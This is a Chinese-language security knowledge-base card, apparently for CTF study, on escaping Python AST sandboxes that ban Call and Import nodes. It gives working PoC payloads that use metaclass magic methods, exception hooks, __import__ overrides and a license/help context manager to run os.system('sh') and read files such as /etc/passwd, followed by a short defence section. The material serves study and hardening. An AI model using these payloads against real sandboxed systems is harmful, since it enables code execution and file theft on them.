---
id: binary-pwn-sandbox-escape-python-ast-no-call-metaclass-magic-exception
title: AST 禁 Call/Import 沙箱的无括号执行：metaclass __getitem__/运算符魔术方法、raise+__iadd__=exec、sys.excepthook 与 __import__ 覆写触发异常、license 上下文读文件
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-ast-no-call-metaclass-magic-exception-hooks
aliases:
- AST 禁 Call 绕过
- metaclass __getitem__ exec
- 魔术方法 无括号调用
- raise __iadd__ exec
- sys.excepthook 逃逸
- __import__ 覆写 KeyError
- license 读文件
tags:
- python
- pyjail
- sandbox-escape
- ast
- metaclass
- magic-method
- exception-hook
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T22:45:14+08:00'
  notes: 已对照原文核对；metaclass __getitem__/运算符、raise+__iadd__、sys.excepthook、__import__ 覆写+KeyError、license 上下文读文件六组 payload 与原文一致；修正文笔误“相等地”→“同样”；原文为 hacktricks 转引，未在本机复现
---

## 一句话结论

AST 沙箱若只黑名单 `ast.Import|ast.ImportFrom|ast.Call`，同样拦不住“非调用节点触发的代码执行”：用 `metaclass` 把 `__getitem__`（或 `__sub__`/`__mul__` 等运算符魔术方法）绑到 `exec`，`Sub[...]` 一次下标即执行；用 `raise RCE` 借异常实例化触发 `__init__` 里的 `__iadd__=exec`；覆盖 `sys.excepthook`、`__builtins__.__import__` 则让任意异常/KeyError 触发恶意构造函数；还可以用 `with` 上下文管理器把 `license` 的 `__enter__` 换成读文件打印机，全程不出现 Call/Import 节点。

## 原理

- **AST 黑名单只看节点类型**：`compile(src, ..., flags=ast.PyCF_ONLY_AST)` 后用 `ast.walk` 检查 `ast.Import/ImportFrom/Call`，被禁的只是语法树里显式的“调用”节点。Python 的很多语法在运行时隐式调用协议方法，但 AST 里对应的是其它节点类型。
- **下标/运算符触发魔术方法**：`Sub['code']` 是 `ast.Subscript`，运行时调用 `type(Sub).__getitem__(Sub,'code')`；若元类定义 `__getitem__ = exec`，就得到 `exec('code')`。同理 `k - 'code'` 走 `__sub__`、`k * 'code'` 走 `__mul__`，`+=` 走 `__iadd__` 等，均不是 Call 节点。
- **raise 实例化异常**：`raise RCE`（RCE 为 Exception 子类）会实例化 RCE → 执行 `__init__`；在 `__init__` 里对 `self` 做 `+= '代码'` 会调用 `__iadd__`（绑定为 `exec`），从而执行任意代码而不写 Call。
- **异常钩子扩大触发面**：`sys.excepthook = X` 后任何未捕获异常都会以 `X(exc_type, exc_value, tb)` 调用 X 的构造函数；`__builtins__.__import__ = X` 后，抛 `KeyError` 时解释器为构造 traceback 会 import 模块，进而调用被替换的 `__import__`——两者都让“异常”变成代码执行入口。
- **with/上下文管理器**：`with (a as b): pass` 会调用 `type(a).__enter__`；把 `help` 类的 `__enter__` 替换成 `license`（`_Printer` 实例，其 `_Printer__filenames` 列表可改），`with` 语句就会打印指定文件内容。全程只有属性赋值、下标、with，没有 Call/Import。
- **为什么成立**：沙箱的检查对象是“语法”而非“运行时可达能力”；只要提供任意协议方法/钩子的赋值能力，就能把执行流导到 `exec`/`eval`/读文件等敏感操作。

## 触发条件

- 沙箱基于 AST 黑名单（仅禁 `Call`/`Import`/`ImportFrom` 等少量节点），且允许 `class`/`with`/`raise`/运算符/下标等语法。
- 执行环境仍可读写 `__builtins__`、`sys` 或类属性（未清空 builtins 或可经继承链取得）。
- 代码被编译执行（`exec(compile(...))`），不是受限解释器。

## 利用步骤

1. 确认沙箱只黑名单 Call/Import，class/with/raise/运算符下标可用。
2. 下标路线：定义元类 `__getitem__ = exec`，类声明 `class Sub(metaclass=Meta): pass`，执行 `Sub['import os; os.system("sh")']`。
3. 运算符路线：`__sub__ = exec` 后 `Sub - 'import os; os.system("sh")'`（其它运算符同理）。
4. 异常路线：`class RCE(Exception): __iadd__=exec; def __init__(self): self += '代码'`，`raise RCE`；或 `sys.excepthook = X; 1/0`；或 `__builtins__.__import__ = X; {}[1337]`。
5. 读文件路线：改 `license._Printer__filenames`，把 `help.__class__.__enter__` 指向 `license`，`with (help as b): pass` 打印文件。

## PoC

```python
# 1) metaclass + 下标（无 Call 节点）
class Metaclass(type):
    __getitem__ = exec
class Sub(metaclass=Metaclass):
    pass
Sub['import os; os.system("sh")']

# 2) 运算符魔术方法
class Metaclass(type):
    __sub__ = exec
class Sub(metaclass=Metaclass):
    pass
Sub - 'import os; os.system("sh")'

# 3) raise 实例化 + __iadd__
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec
raise RCE

# 4) 异常钩子
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0

# 5) __import__ 覆写 + KeyError
class X():
    def __init__(self, a, b, c, d, e):
        self += "print(open('flag').read())"
    __iadd__ = eval
__builtins__.__import__ = X
{}[1337]

# 6) license 上下文读文件
__builtins__.__dict__["license"]._Printer__filenames = ["/etc/passwd"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## 变体与关联

- 与库内 `binary-pwn-sandbox-escape-ast-whitelist-no-call-decorator-lambda-docstring`（装饰器 + lambda + `__build_class__` 劫持）互补：本篇是同一“禁 Call”约束下的元类/魔术方法/异常钩子/上下文管理器路线。
- 与 `binary-pwn-sandbox-escape-python-ast-joinedstr-ctypes-open`（f-string 节点未递归）互补：那条利用 AST 检查遗漏，本篇利用运行时隐式调用协议。
- 这些 payload 依赖 `exec`/`eval` 可写与 builtins 可访问；若 builtins 被清空，需先沿继承链取回（见子类遍历卡）。

## 检测与防御

- AST 校验改用“节点白名单”（只允许 `Expression`、常量、少量安全 BinOp 等），而不是黑名单；禁用 `ClassDef`（尤其 metaclass）、`With`、`Raise`、`Subscript`、`Attribute`、`AugAssign` 与装饰器。
- 执行环境清空 builtins 并禁止访问 `__builtins__`/`sys`/类属性；不要用 Python 层 AST 沙箱承载不可信代码，改用独立进程 + seccomp/容器。
- 对 `license`/`help`/`pydoc` 等带文件读取或交互能力的标准库入口做显式禁用。
